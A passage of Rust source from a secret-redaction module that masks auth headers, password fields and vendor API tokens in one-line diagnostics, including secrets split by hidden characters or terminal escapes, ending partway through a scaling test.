fn next_header_name(b: &[u8], from: usize, rules: Rules) -> Option<(usize, usize)> {
    const NAMES: [&str; 4] = [
        "proxy-authorization",
        "authorization",
        "x-api-key",
        "private-token",
    ];
    (from..b.len()).find_map(|i| {
        // A JSON-escaped break (`\n`, `\r`) before the name is a boundary (chela#67), and so is
        // a JSON-escaped tab (`\t`, chela#440).
        let escaped = rules == Rules::New
            && i >= 2
            && b[i - 2] == b'\\'
            && matches!(b[i - 1], b'n' | b'r' | b't');
        let after = i > 0
            && !escaped
            && (b[i - 1].is_ascii_alphanumeric() || matches!(b[i - 1], b'-' | b'_'));
        let name = NAMES.iter().find(|n| {
            b[i..]
                .get(..n.len())
                .is_some_and(|w| w.eq_ignore_ascii_case(n.as_bytes()))
        });
        name.filter(|_| !after).map(|n| (i, n.len()))
    })
}

/// W3-B: the spans of the new rules on `text`, the output of main's scrub, whose markers are
/// opaque. They only add masks.
/// - chela#1377: every auth-header keyword in one monotonic scan, each recognised anchored
///   at the keyword ([`header_head`], on a haystack cut after the next keyword), so a header
///   main's capture consumed is masked with main's value logic.
/// - chela#1387: an unknown-scheme token, after a header whose scheme word main masked alone
///   (`tokens`, collected by [`base_spans`]), or in a header main never reached.
/// - chela#1376: JSON/YAML `password:` values.
fn post_spans(
    text: &str,
    tokens: &[(String, bool)],
    markers: &[Range<usize>],
    rules: Rules,
) -> Vec<Span> {
    let b = text.as_bytes();
    // The emitted marker holding offset `p`, if any.
    let opaque = |p: usize| {
        let i = markers.partition_point(|m| m.end <= p);
        markers.get(i).filter(|m| m.start <= p)
    };
    let set: std::collections::HashMap<&str, bool> =
        tokens.iter().map(|(t, c)| (t.as_str(), *c)).collect();
    let span = |range: Range<usize>, label: &str| Span {
        range,
        label: label.to_string(),
        known: false,
    };
    let mut spans = Vec::new();
    let mut from = 0;
    while let Some((k, n)) = next_header_name(b, from, rules) {
        if let Some(m) = opaque(k) {
            from = m.end;
            continue;
        }
        let next = next_header_name(b, k + n, rules).map_or(text.len(), |(p, _)| p);
        from = next;
        let Some(caps) = header_head().captures(&text[k..text.len().min(next + 1)]) else {
            continue;
        };
        let start = k + caps.name("s").map_or(0, |m| m.start());
        let mut end = start;
        if let Some(m) = opaque(start) {
            // A scheme word main masked alone (an emitted marker), then its token.
            if m.start != start || text.get(m.clone()) != Some("[REDACTED:auth-header]") {
                from = from.max(m.end);
                continue;
            }
            let t = m.end + gap(&b[m.end..]);
            let tok = token_run(&b[t..], rules);
            if let Some(capped) = set.get(&text[t..t + tok]).filter(|_| tok > 0) {
                end = t + if *capped { capped_end(&text[t..]) } else { tok };
                spans.push(span(t..end, "auth-header"));
            }
        } else {
            let (len, _) = unquoted_header_len(&text[start..]);
            end = start + len;
            if caps.name("q").is_some() {
                // The one-character capture: a quoted value runs to its true end.
                end = end.max(quoted_mask_end(b, start)).max(start + 1);
            } else if let Some((_, e)) = unknown_scheme_token(&text[start..], len, rules) {
                end = start + e;
            }
            if end > start
                && (caps.name("q").is_some() || !is_benign_header_value(&text[start..end]))
            {
                spans.push(span(start..end, "auth-header"));
            }
        }
        from = from.max(end);
    }
    spans.extend(password_spans(text, |p| opaque(p).is_some()).0);
    spans
}

/// W3-B (chela#1376): JSON/YAML `password:` value spans in `text`, and the bytes read. A
/// value scanned once is never scanned again: a candidate inside it, masked or not, is part
/// of that scalar, so the work is linear. `opaque` marks emitted markers.
fn password_spans(text: &str, opaque: impl Fn(usize) -> bool) -> (Vec<Span>, usize) {
    let b = text.as_bytes();
    let (mut spans, mut field_end, mut work) = (Vec::new(), 0, 0);
    for caps in password_field().captures_iter(text) {
        let start = caps.name("s").map_or(0, |m| m.start());
        // `Password::new`, `password := v`: not a value.
        if start < field_end || opaque(start) || matches!(b.get(start), Some(b':' | b'=')) {
            continue;
        }
        if closes_call_string(b, caps.name("k").map_or(0, |m| m.start()), start) {
            continue;
        }
        let (end, quoted) = match quoted_end(b, start) {
            Some(end) => (end, true),
            None if caps.name("cq").is_none() => {
                let (end, read) = yaml_value_scan(b, start);
                work += read;
                (end, false)
            }
            None => (bare_param_end(b, start), false),
        };
        field_end = end;
        let value = &b[start..end];
        work += value.len();
        let placeholder = value.iter().enumerate().any(|(k, c)| {
            *c == b'%'
                && !value
                    .get(k + 1..k + 3)
                    .is_some_and(|h| h.iter().all(u8::is_ascii_hexdigit))
        });
        let path = value
            .first()
            .is_some_and(|c| c.is_ascii_alphabetic() || *c == b'_')
            && value
                .iter()
                .all(|c| c.is_ascii_alphanumeric() || b"_.".contains(c));
        let null = value.eq_ignore_ascii_case(b"null") || value == b"~";
        let rejected = if quoted {
            value.iter().all(|c| b"\"'\\".contains(c))
        } else {
            null || placeholder || path && b.get(end) == Some(&b'(')
        };
        if end > start && !rejected {
            spans.push(Span {
                range: start..end,
                label: "auth-param".to_string(),
                known: false,
            });
        }
    }
    (spans, work)
}

/// chela#1014: a provider or subprocess diagnostic made safe for one stderr line —
/// scrubbed, then [`crate::text::sanitize_one_line`], then scrubbed again. The first pass
/// sees the raw text (a multi-line key, a value holding a control character); the second
/// sees what the terminal will show, so a secret re-joined by a stripped character is
/// caught. The result is a fixed point of the scrub (B11 r2, N1): chela#1295, a mask can
/// rejoin text into a new credential shape, so the second pass repeats until nothing changes
/// (each pass only masks more; the cap is a backstop).
///
/// W3-B: main's loop runs unchanged ([`base_one_line`]); the W3-B rules then mask its
/// output ([`post_spans`]) and the loop runs again, until nothing changes. Each step only
/// adds masks to main's result, so no byte main hides can show. chela#66 #67 #54: that whole
/// loop is [`Rules::Main`], on the original text. The structural rules (a YAML block, a value
/// on the next line) find their spans on that same original, where the line breaks still exist,
/// and are mapped onto main's output by byte origin; the [`Rules::New`] loop then runs over
/// the result. Nothing new ever changes the text main's rules read.
#[must_use]
pub fn scrub_one_line(text: &str) -> String {
    withhold_split(text, &scrub_line, &|_, _| Vec::new(), &|_| false)
}

/// [`scrub_one_line`] before [`withhold_split`].
fn scrub_line(text: &str) -> String {
    scrub_line_once(text, true)
}

fn scrub_line_once(text: &str, finish: bool) -> String {
    // Inside an `only_rules(Only::Main, ..)` scope this is main's sink alone: the legacy
    // reference every sink is held to.
    if current_only() == Some(Only::Main) {
        return main_one_line(text);
    }
    // chela#44 round 3c: main's exact rule set first, then rule A's masks on its finished
    // line, so every byte main masks stays masked.
    if rule_a_mode().is_none() {
        let floor = without_rule_a(|| scrub_line(text));
        let mut spans = rule_a_spans(&floor);
        // r554 round 2: rule A also reads the original, and those spans are placed on the line
        // by alignment. The sanitizer drops an OSC sequence's ESC and BEL but keeps its body, so
        // on the line a title glues to the key after it (`]0;tcredential=v`); and a key that an
        // earlier mask on the line swallowed (`x-api-key: v status=done pwd=S`) still masks its
        // own value.
        let on_original = rule_a_spans(text);
        if !on_original.is_empty() {
            spans.extend(place_by_alignment(text, &floor, on_original));
            // PR 567: rule A's spans as before its extra values, placed on their own (see
            // below), so those extra values never move where alignment puts the rest.
            if extras() {
                let base = without_extras(|| rule_a_spans(text));
                spans.extend(without_extras(|| place_by_alignment(text, &floor, base)));
            }
        }
        // chela#440/#541 (PR 567): the producers that only add masks join here, on the finished
        // line, never before a rule reads it: the nested-YAML and same-indent-list block rule,
        // and (the line keeps ZWNJ/ZWJ: scripts, emoji) the credentials read on the text without
        // its joiners. Each is placed on its own: alignment reads the ends of the spans it
        // places, so one set never moves where another lands.
        for extra in [block_extra_spans(text), joiner_split_spans(text)] {
            spans.extend(place_by_alignment(text, &floor, extra));
        }
        let hidden = hidden_split_spans(text, |_| Vec::new());
        let added = !hidden.is_empty();
        spans.extend(place_by_alignment(text, &floor, hidden));
        let mut out = replace_spans(&floor, spans);
        // Only a new split mask can require another pass over the finished line.
        if finish && added {
            for _ in 0..8 {
                let next = scrub_line_once(&out, false);
                if next == out {
                    break;
                }
                out = next;
            }
        }
        return out;
    }
    // Main's whole pipeline runs first on the original text, as on main, and tracks where each
    // byte of its output came from. The new rules then find their spans on the same original
    // (a YAML block, a value on the next line, the escaped line breaks), and those spans are
    // mapped onto main's output by that origin: they only add masks to it and never change
    // the text main's rules read, so every byte main hides stays hidden (chela#66 round 1).
    let mut extra = block_spans(text, true);
    extra.extend(new_shape_spans(text));
    if let Some(view) = escape_view(text) {
        extra.extend(snap(block_spans(&view, true), text, &view));
    }
    // The origins are only kept when there is something to place.
    let mut org: Option<Org> =
        (!extra.is_empty()).then(|| (0..text.len() as u32).map(|i| (i, i + 1)).collect());
    let mut markers = Vec::new();
    let main = one_line(
        text,
        Rules::Main,
        &mut markers,
        &mut Vec::new(),
        org.as_mut(),
    );
    let spans = org.map_or_else(Vec::new, |o| {
        spans_from_origin(&main, &o, &markers, extra, false)
    });
    let (added, map) = replace_mapped(&main, spans);
    let mut markers = carry_markers(&markers, &map);
    // The tokens after an unknown scheme are read where the scheme word is still visible: in
    // the original text.
    let mut tokens = Vec::new();
    let _ = scan_base(text, &mut tokens, Rules::New);
    one_line(&added, Rules::New, &mut markers, &mut tokens, None)
}

/// chela#541 item 6: ZWNJ and ZWJ, the zero-width joiners the one-line cleaner keeps.
fn is_joiner(c: char) -> bool {
    matches!(c, '\u{200C}' | '\u{200D}')
}

/// chela#541 item 6: the credential spans of `text` read with its ZWNJ/ZWJ removed, as ranges
/// of `text`: a value a joiner splits (`ghp_ab<ZWJ>cd…`) and a key one splits
/// (`pa<ZWJ>ssword=v`). They only join the spans found on `text` itself.
fn joiner_split_spans(text: &str) -> Vec<Span> {
    if !extras() || !text.contains(is_joiner) {
        return Vec::new();
    }
    let (mut view, mut at) = (
        String::with_capacity(text.len()),
        Vec::with_capacity(text.len()),
    );
    for (i, c) in text.char_indices().filter(|(_, c)| !is_joiner(*c)) {
        view.push(c);
        at.extend((0..c.len_utf8()).map(|k| i + k));
    }
    pattern_spans(&view)
        .into_iter()
        .filter(|s| s.range.start < s.range.end)
        .map(|s| Span {
            range: at[s.range.start]..at[s.range.end - 1] + 1,
            ..s
        })
        .collect()
}

/// Terminal forms shared with whole-text withholding. String bodies stop at another opener.
macro_rules! terminal_forms {
    ($tail:literal, $csi:literal, $strings:literal, $intro:literal, $escaped:literal, $c1:literal, $end:literal) => {
        concat!(
            r"(?P<terminal>\x1b",
            $intro,
            r"[^\x07\x1b\x{9c}]*(?:\x07|\x1b\\|\x{9c}",
            $tail,
            r")|(?i:\\+(?:u001b|x1b|033|e))",
            $intro,
            $escaped,
            r"(?:\x07|\x1b\\|\x{9c}|(?i:\\+(?:u0007|x07|007|a|(?:u001b|x1b|033|e)\\+))",
            $end,
            $tail,
            r")|(?:\x1b|(?i:\\+(?:u001b|x1b|033|e)))(?:\[[0-?]*[ -/]*(?:[@-~]",
            $tail,
            r")|[ -/]*(?:[0-~]",
            $tail,
            r"))|(?:\x{9b}",
            $csi,
            r")[0-?]*[ -/]*(?:[@-~]",
            $tail,
            r")|(?:[\x{90}\x{98}\x{9d}-\x{9f}]",
            $strings,
            r")",
            $c1,
            r"(?:\x07|\x1b\\|\x{9c}",
            $end,
            $tail,
            r"))"
        )
    };
}

const HIDDEN: &str = concat!(
    terminal_forms!(
        "",
        "",
        "",
        r"(?i:[\]PX^_])",
        r"[^\\\x07\x1b\x{9c}]*",
        r"[^\x07\x1b\x{90}\x{98}\x{9c}-\x{9f}]*",
        ""
    ),
    r"|\[(?:[0-9;?]+[A-Za-z]|[mK])|(?i:\\+(?:u00|x)(?:0[0-8bcef]|1[0-9a-f]|7f|ad)|\\+u(?:00[89][0-9a-f]|200[b-f]|202[013-5789a-f]|206[0-9a-f]|03[0-6][0-9a-f]|180[b-f]|115f|1160|3164|ffa0|fe0[0-9a-f]|feff)|&(?:zwn?j|shy);|\\+(?-i:[abfv])|\\+(?:(?-i:r)|x0d|u000d)(?:\\+(?:n|x0a|u000a))?)"
);

// Interpret JSON Unicode escapes with the same predicate as literal characters.
const DISPLAY_HIDDEN: &str = concat!(
    terminal_forms!(
        r"|\z",
        r"|(?i:\\+u009b)",
        r"|(?i:\\+u00(?:90|98|9[d-f]))",
        r"[\]PX^_]",
        // A backslash is part of the title unless a letter that can start an escape follows it.
        r"(?:[^\\\x07\x1b\x{9c}]|\\+[^\\\x07\x1b\x{9c}uUxX0eEaA])*",
        r"(?:[^\\\x07\x1b\x{90}\x{98}\x{9c}-\x{9f}]|\\+[^\\\x07\x1b\x{90}\x{98}\x{9c}-\x{9f}uUxX0eEaA])*",
        r"|(?i:\\+u00(?:07|9c))"
    ),
    r"|(?P<escaped>(?i:\\+u[d][89ab][0-9a-f]{2}\\+u[d][c-f][0-9a-f]{2}|\\+u[0-9a-f]{4}))"
);

/// Read only registered values and vendor tokens across hidden gaps.
#[must_use]
pub fn hidden_split_spans(text: &str, known: impl FnOnce(&str) -> Vec<Span>) -> Vec<Span> {
    #[cfg(test)]
    if !HIDDEN_SPLITS.get() {
        return Vec::new();
    }
    if !extras() || current_only().is_some() || !text.contains(|c| c == '\\' || display_hidden(c)) {
        return Vec::new();
    }
    static FORMS: OnceLock<Regex> = OnceLock::new();
    let forms = FORMS.get_or_init(|| Regex::new(DISPLAY_HIDDEN).expect("hidden forms compile"));
    let (mut view, mut at, mut sequence_ends) = (String::new(), Vec::new(), Vec::new());
    let mut from = 0;
    let mut keep = |part: Range<usize>| {
        for (i, c) in text[part.clone()].char_indices() {
            let i = part.start + i;
            if !display_hidden(c) {
                view.push(c);
                at.extend(i..i + c.len_utf8());
            }
        }
    };
    for caps in forms.captures_iter(text) {
        let m = caps.get(0).expect("whole match");
        let sequence = caps.name("terminal").is_some();
        if sequence || escaped_hidden(m.as_str()) {
            keep(from..m.start());
            if sequence {
                sequence_ends.push(m.end());
            }
            from = m.end();
        }
    }
    keep(from..text.len());
    if view.len() == text.len() {
        return Vec::new();
    }
    let mut found = known(&view);
    let mut old = None;
    for (i, mut range) in vendor_matches(&view) {
        // A complete token ends at an invisible gap, but not at a colour change.
        if at[range.end - 1] - at[range.start] < range.len() {
            continue;
        }
        let old = old.get_or_insert_with(|| {
            let mut old: Vec<_> = vendor_matches(text)
                .map(|(i, r)| ((patterns()[i].1, r.start), r.end))
                .collect();
            old.sort_unstable();
            old
        });
        let label = patterns()[i].1;
        let key = (label, at[range.start]);
        let j = old.partition_point(|&(k, _)| k <= key);
        if j > 0 && old[j - 1].0 == key {
            let end = old[j - 1].1;
            let cut = at.partition_point(|&a| a < end);
            if cut < range.end
                && at[cut - 1] + 1 == end
                && end < at[cut]
                && sequence_ends
                    .get(sequence_ends.partition_point(|&e| e <= end))
                    .is_none_or(|&e| e > at[cut])
            {
                range.end = cut;
            }
        }
        found.push(Span {
            range,
            label: label.to_string(),
            known: false,
        });
    }
    found.retain_mut(|s| {
        if s.range.is_empty() {
            return false;
        }
        let range = at[s.range.start]..at[s.range.end - 1] + 1;
        let crosses_gap = range.len() > s.range.len();
        s.range = range;
        crosses_gap
    });
    found
}

fn escaped_hidden(form: &str) -> bool {
    let units = form.split('\\').filter_map(|unit| {
        unit.get(1..)
            .and_then(|hex| u16::from_str_radix(hex, 16).ok())
    });
    char::decode_utf16(units)
        .next()
        .and_then(Result::ok)
        .is_some_and(display_hidden)
}

fn display_hidden(c: char) -> bool {
    // Keep real line and word breaks. ESC and C1 are handled as sequences when present.
    (!c.is_control() || matches!(c, '\x1b' | '\u{80}'..='\u{9f}')) && whole_text_hidden(c)
}

/// Display patterns with a vendor opener; JWTs and generic credential shapes stay out.
const VENDOR: [usize; 11] = [0, 1, 2, 3, 4, GLUED_SK, 6, AWS_KEY_ID, 13, 14, NEW_SHAPES];

fn vendor_matches(text: &str) -> impl Iterator<Item = (usize, Range<usize>)> + '_ {
    VENDOR.into_iter().flat_map(move |i| {
        patterns()[i].0.find_iter(text).filter_map(move |m| {
            let token = m.as_str();
            let opener = match i {
                3 | 4 | GLUED_SK => ["sk-ant-", "sk-proj-", "sk-svcacct-", "sk-admin-"]
                    .into_iter()
                    .find(|o| token.starts_with(o))
                    .map_or(3, str::len),
                0 | AWS_KEY_ID | NEW_SHAPES => 4,
                1 => 11,
                6 | 13 => 5,
                _ => 6,
            };
            ((i != GLUED_SK || glued_sk_is_key(text, &m))
                && (i != AWS_KEY_ID || token.len() == 20)
                && !is_placeholder(token, opener))
            .then(|| (i, m.range()))
        })
    })
}

fn whole_text_hidden(c: char) -> bool {
    matches!(c, '\r' | '\u{115f}' | '\u{1160}' | '\u{3164}' | '\u{ffa0}')
        || !crate::text::shown_or_break(c)
}

/// `text` without hidden forms, with escaped CRLF treated as a break, and each byte's origin.
fn bare(text: &str, hidden: Option<&Regex>) -> (String, Vec<usize>) {
    let (mut view, mut at, mut from) = (String::new(), Vec::new(), 0);
    let mut keep = |part: Range<usize>, escaped_break: bool| {
        for (offset, c) in text[part.clone()].char_indices() {
            let i = part.start + offset;
            if !whole_text_hidden(c) || (c == '\r' && text.as_bytes().get(i + 1) == Some(&b'\n')) {
                view.push(if escaped_break { '\n' } else { c });
                at.extend(i..i + c.len_utf8());
            }
        }
    };
    if let Some(hidden) = hidden {
        for gap in hidden.find_iter(text) {
            keep(from..gap.start(), false);
            let form = gap.as_str().trim_start_matches('\\');
            if form.split_once('\\').is_some_and(|(cr, _)| {
                cr == "r" || cr.eq_ignore_ascii_case("x0d") || cr.eq_ignore_ascii_case("u000d")
            }) {
                // Keep every byte of the pair as a break so neither edge counts its letters.
                keep(gap.range(), true);
            }
            from = gap.end();
        }
    }
    keep(from..text.len(), false);
    (view, at)
}

fn withholding_marker(text: &str, known: &dyn Fn(&str) -> bool) -> bool {
    // Registered names containing `]` are not supported by withholding's marker check.
    FINAL_MARKERS.contains(&text)
        || genuine_marker_len(text, &|label| label == PEM_NOTE_LABEL || known(label)).is_some()
}

fn marker_split_shows(out: &str, known_label: &dyn Fn(&str) -> bool, hidden: &Regex) -> bool {
    let mut marks = marker_ranges(out)
        .filter(|m| withholding_marker(&out[m.clone()], known_label))
        .peekable();
    if marks.peek().is_none() {
        return false;
    }
    // Scan each gap once; an ESC in a gap must not consume a marker's opening bracket.
    let token = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-');
    let mut prev_end = 0;
    for mark in marks.map(Some).chain([None]) {
        let end = mark.as_ref().map_or(out.len(), |m| m.start);
        let gap = &out[prev_end..end];
        if gap.len() > 8 {
            let (view, at) = bare(gap, Some(hidden));
            let bytes = view.as_bytes();
            let head = bytes.iter().take_while(|&&b| token(b)).count();
            let tail = bytes.iter().rev().take_while(|&&b| token(b)).count();
            // From the marker to the far end of the run, hidden bytes make the original extent
            // exceed the visible length. A form past that end (a color reset) splits nothing.
            if prev_end != 0 && head >= 8 && at[head - 1] + 1 > head
                || mark.is_some() && tail >= 8 && gap.len() - at[at.len() - tail] > tail
            {
                return true;
            }
        }
        if let Some(mark) = mark {
            prev_end = mark.end;
        }
    }
    false
}

/// The known values a caller finds on a view of a text (its bytes' places in the text are the
/// second argument), as ranges of the text.
pub type FindKnown<'a> = &'a dyn Fn(&str, &[usize]) -> Vec<Span>;

/// chela#601: Return `sink(text)` or withhold all of it if a split registered value or vendor
/// token still shows, if a run beside a recognized mask has at least eight token characters and
/// a hidden form before its far end, or if a text with a split value holds a mask we did not write.
#[must_use]
pub fn withhold_split(
    text: &str,
    sink: &dyn Fn(&str) -> String,
    known: FindKnown<'_>,
    known_label: &dyn Fn(&str) -> bool,
) -> String {
    if !WITHHOLDS.with(std::cell::Cell::get) {
        return sink(text);
    }
    // Intermediate sinks must produce their ordinary text for the whole-text decision.
    let out = with_withholds(false, || sink(text));
    if current_only().is_some() {
        return out;
    }
    let has_hidden = text.contains(|c| matches!(c, '\\' | '[' | '&') || whole_text_hidden(c));
    if !has_hidden && !out.contains("[REDACTED:") {
        return out;
    }
    static HIDDEN_RE: OnceLock<Regex> = OnceLock::new();
    static BARE_ESC_RE: OnceLock<Regex> = OnceLock::new();
    let hidden = HIDDEN_RE.get_or_init(|| Regex::new(HIDDEN).expect("hidden forms compile"));
    if marker_split_shows(&out, known_label, hidden) {
        return "[REDACTED:unaligned]".into();
    }
    if !has_hidden {
        return out;
    }
    // An escaped ESC can stand alone or be followed by a terminal sequence.
    let esc = BARE_ESC_RE.get_or_init(|| Regex::new(r"\\+(?i:u001b|x1b)").unwrap());
    let mut views = vec![
        bare(text, None),
        bare(text, Some(hidden)),
        bare(text, Some(esc)),
    ];
    views.retain(|(view, _)| view.len() < text.len());
    views.dedup();
    if split_shows(text, &out, &views, known, known_label, hidden) {
        "[REDACTED:unaligned]".into()
    } else {
        out
    }
}

fn split_shows(
    text: &str,
    out: &str,
    views: &[(String, Vec<usize>)],
    known: FindKnown<'_>,
    known_label: &dyn Fn(&str) -> bool,
    hidden: &Regex,
) -> bool {
    let mut values: Vec<Span> = views.iter().flat_map(|(v, at)| known(v, at)).collect();
    // HIDDEN's escaped C0 range also matches both bare ESC spellings.
    values.retain(|s| {
        s.range.end <= text.len()
            && bare(&text[s.range.clone()], Some(hidden)).0.len() < s.range.len()
    });
    for (view, at) in views {
        values.extend(vendor_matches(view).filter_map(|(_, r)| {
            let range = at[r.start]..at[r.end - 1] + 1;
            (range.len() > r.len()).then_some(Span {
                range,
                label: String::new(),
                known: false,
            })
        }));
    }
    if values.is_empty() {
        return false;
    }
    // A byte map makes both the end hints and the overlap checks constant time.
    let mut ends = vec![false; text.len() + 1];
    let mut covered = vec![0; text.len()];
    for s in values {
        ends[s.range.end] = true;
        covered[s.range.start] = covered[s.range.start].max(s.range.end);
    }
    let mut furthest = 0;
    for end in &mut covered {
        furthest = furthest.max(*end);
        *end = furthest;
    }
    let (origin, markers) = align_origin(text, out, |end| ends[end as usize]);
    // A bracket we did not write may have shifted the alignment of the surrounding text.
    if markers
        .iter()
        .any(|m| !withholding_marker(&out[m.clone()], known_label))
    {
        return true;
    }
    let visible = |part: Range<usize>| {
        let (shown, at) = bare(&out[part.clone()], Some(hidden));
        shown.char_indices().any(|(i, c)| {
            let (start, end) = origin[part.start + at[i]];
            // A literal origin's u32 end can wrap to zero for a sufficiently large input.
            c.is_alphanumeric()
                && (end == 0 || covered[(end as usize).min(text.len()) - 1] > start as usize)
        })
    };
    let mut from = 0;
    for mark in markers {
        if visible(from..mark.start) {
            return true;
        }
        from = mark.end;
    }
    visible(from..out.len())
}

/// The spans of the [`PATTERNS`] only [`Rules::New`] reads (a Google API key, a glued JWT), on
/// `text`. [`scrub_one_line`] places them by byte origin like the block rule: a main mask
/// inside such a token (`AIza…sk-…`) would otherwise leave its head visible.
fn new_shape_spans(text: &str) -> Vec<Span> {
    patterns()[NEW_SHAPES..]
        .iter()
        .flat_map(|(re, label)| {
            re.find_iter(text).map(|m| Span {
                range: m.range(),
                label: (*label).to_string(),
                known: false,
            })
        })
        .collect()
}

/// The most characters of a body's message that [`error_message_line`] keeps.
const ERROR_MESSAGE_MAX: usize = 300;

/// chela#464: a provider error line (`<label> returned <status>: <body>`) whose body is a
/// JSON object, with the body replaced by its message (`error.message`, then `detail`, then
/// `message`). `redacted` is the line AFTER the caller's redaction; it is scrubbed to one
/// line here first, so the message is read from the very text the sink showed before, and
/// it is shown only when it stands in that text character for character: one spelled with
/// JSON escapes leaves the line as it was. The message is cut at [`ERROR_MESSAGE_MAX`]
/// characters, and the new line goes through `redact` and the scrub once more, so words
/// that dropping the rest of the body brought together are masked like any other text.
/// `None`: nothing to shorten, the caller shows the line as before.
#[must_use]
pub fn error_message_line(redacted: &str, redact: &dyn Fn(&str) -> String) -> Option<String> {
    // Any other error line costs one search here, not a scrub.
    if !redacted.contains(" returned ") {
        return None;
    }
    // chela#541 item 6: the error line shows no ZWNJ/ZWJ. They are dropped only from the line
    // already redacted and scrubbed (with the joiner-folded spans [`scrub_one_line`] adds),
    // never before, so every mask of the line as it came stays. Dropping them can bring a
    // known value or a key back together (`s3cr<ZWNJ>et`): the joined line goes through
    // `redact` and the scrub once more, which only adds masks.
    let finish = |short: String| {
        let line = scrub_one_line(&redact(&short));
        if !extras() || !line.contains(is_joiner) {
            return line;
        }
        let joined: String = line.chars().filter(|c| !is_joiner(*c)).collect();
        scrub_one_line(&redact(&joined))
    };
    let shorten = |line: &str, shown: Option<&str>| {
        let (open, close, message) = error_message_parts(line)?;
        let shown = shown.unwrap_or(&message);
        Some(finish(format!(
            "{}{shown}{}",
            &line[..open],
            &line[close..]
        )))
    };
    let whole = scrub_one_line(redacted);
    let head = shorten(&whole, None);
    if !extras() {
        return head;
    }
    // PR 567 review M2: a mask of the PR 567 producers that swallows the JSON close (`None`
    // above) or moves the cut must not cost the shortening: the message is also read and cut
    // on the line as the code before them scrubbed it. That line is kept when it shows nothing
    // the line above (what the caller shows otherwise) hides; else with its message masked.
    let main = without_extras(|| scrub_one_line(redacted));
    if main == whole {
        return head;
    }
    let shown = head.as_deref().unwrap_or(&whole);
    [None, Some("[REDACTED:unaligned]")]
        .into_iter()
        .filter_map(|message| shorten(&main, message))
        .find(|short| shows_no_more(short, shown))
        .or(head)
}

/// The JSON body of an error line (`<label> returned <status>: <body>`) as `line[open..close]`,
/// and its message cut at [`ERROR_MESSAGE_MAX`] characters (see [`error_message_line`]).
fn error_message_parts(line: &str) -> Option<(usize, usize, String)> {
    let label = line.find(" returned ")?;
    let open = label + line[label..].find(": {")? + 2;
    let mut values = serde_json::Deserializer::from_str(&line[open..]).into_iter();
    let json: serde_json::Value = values.next()?.ok()?;
    let close = open + values.byte_offset();
    let fields = [
        json.pointer("/error/message"),
        json.get("detail"),
        json.get("message"),
    ];
    let spelled = (fields.into_iter().flatten())
        .find_map(|value| value.as_str().filter(|text| !text.trim().is_empty()))?;
    if !line[open..close].contains(&format!("\"{spelled}\"")) {
        return None;
    }
    let message = spelled.trim();
    let shown = match message.char_indices().nth(ERROR_MESSAGE_MAX) {
        Some((cut, _)) => format!("{}…", message[..cut].trim_end()),
        None => message.to_string(),
    };
    Some((open, close, shown))
}

/// Whether every char `new` shows outside a marker (a cut's `…` and a joiner aside) is, in
/// order, a char `old` shows outside one.
fn shows_no_more(new: &str, old: &str) -> bool {
    let bare = |text: &str| {
        let (mut out, mut rest) = (String::with_capacity(text.len()), text);
        while let Some(at) = rest.find("[REDACTED:") {
            out.push_str(&rest[..at]);
            let body = &rest[at + "[REDACTED:".len()..];
            match body.find(']').filter(|&end| is_marker_label(&body[..end])) {
                Some(end) => rest = &body[end + 1..],
                None => {
                    out.push_str("[REDACTED:");
                    rest = body;
                }
            }
        }
        out.push_str(rest);
        out.retain(|c| c != '…' && !is_joiner(c));
        out
    };
    let old = bare(old);
    let mut rest = old.chars();
    bare(new).chars().all(|c| rest.any(|d| d == c))
}

/// Main's [`scrub_one_line`], alone: the reference the new one must stay a superset of.
fn main_one_line(text: &str) -> String {
    one_line(text, Rules::Main, &mut Vec::new(), &mut Vec::new(), None)
}

/// [`scrub_one_line`]'s fixed-point loop under one rule set. `markers` are the emitted markers
/// of `text`; the result's are left in it.
fn one_line(
    text: &str,
    rules: Rules,
    markers: &mut Vec<Range<usize>>,
    tokens: &mut Vec<(String, bool)>,
    mut org: Option<&mut Org>,
) -> String {
    let mut out = base_one_line(text, tokens, markers, rules, org.as_deref_mut());
    for _ in 0..8 {
        let (post, map) = replace_org(
            &out,
            post_spans(&out, tokens, markers, rules),
            org.as_deref_mut(),
        );
        let mut carried = carry_markers(markers, &map);
        let next = base_one_line(&post, tokens, &mut carried, rules, org.as_deref_mut());
        if next == out {
            break;
        }
        (out, *markers) = (next, carried);
    }
    out
}

/// Main's [`scrub_one_line`] loop over [`scan_base`] (origin/main 903b213e under
/// [`Rules::Main`]). `markers`, the emitted markers in `text`, is carried to the result.
fn base_one_line(
    text: &str,
    tokens: &mut Vec<(String, bool)>,
    markers: &mut Vec<Range<usize>>,
    rules: Rules,
    mut org: Option<&mut Org>,
) -> String {
    let mut base = |t: &str, m: &[Range<usize>], org: Option<&mut Org>| {
        let (out, map) = replace_org(t, scan_base(t, tokens, rules), org);
        let m = carry_markers(m, &map);
        (out, m)
    };
    let (mut out, mut ms) = base(text, markers, org.as_deref_mut());
    for _ in 0..8 {
        let (clean, cm) = sanitize_markers(&out, &ms, org.as_deref_mut());
        let (next, nm) = base(&clean, &cm, org.as_deref_mut());
        if next == out {
            break;
        }
        (out, ms) = (next, nm);
    }
    *markers = ms;
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    use crate::scale_budget::*;

    /// chela#62: the helper passes a linear cost, fails a quadratic one, and fails fast.
    #[test]
    fn scales_linearly_separates_linear_from_quadratic() {
        let ms = |n: usize| Duration::from_micros(n as u64);
        assert!(scales_linearly(ms, 16_000, 128_000, 16).is_ok());
        // A passing first round stops the loop: 3 small and 2 big samples, no more rounds.
        let mut calls = 0;
        let counted = |n: usize| {
            calls += 1;
            ms(n)
        };
        assert!(scales_linearly(counted, 16_000, 128_000, 16).is_ok());
        assert_eq!(calls, 3 + 2);
        let quad = |n: usize| Duration::from_micros((n as u64) * (n as u64) / 1000);
        assert!(scales_linearly(quad, 16_000, 128_000, 16).is_err());
        // No slack: a cost just over the ratio fails, just under passes.
        let over = |n: usize| ms(if n > 100_000 { n * 17 / 8 } else { n });
        assert!(scales_linearly(over, 16_000, 128_000, 16).is_err());
        let under = |n: usize| ms(if n > 100_000 { n * 15 / 8 } else { n });
        assert!(scales_linearly(under, 16_000, 128_000, 16).is_ok());
        // A whole round of loaded big-size samples is outvoted by a later quiet round.
        let mut big_calls = 0;
        let noisy = |n: usize| {
            if n < 100_000 {
                return ms(n);
            }
            big_calls += 1;
            if big_calls <= 2 {
                Duration::from_secs(5)
            } else {
                ms(n)
            }
        };
        assert!(scales_linearly(noisy, 16_000, 128_000, 16).is_ok());
        // A small-size overrun stops at once: one call, and no big-size run.
        let mut seen = 0;
        let runaway = |_| {
            seen += 1;
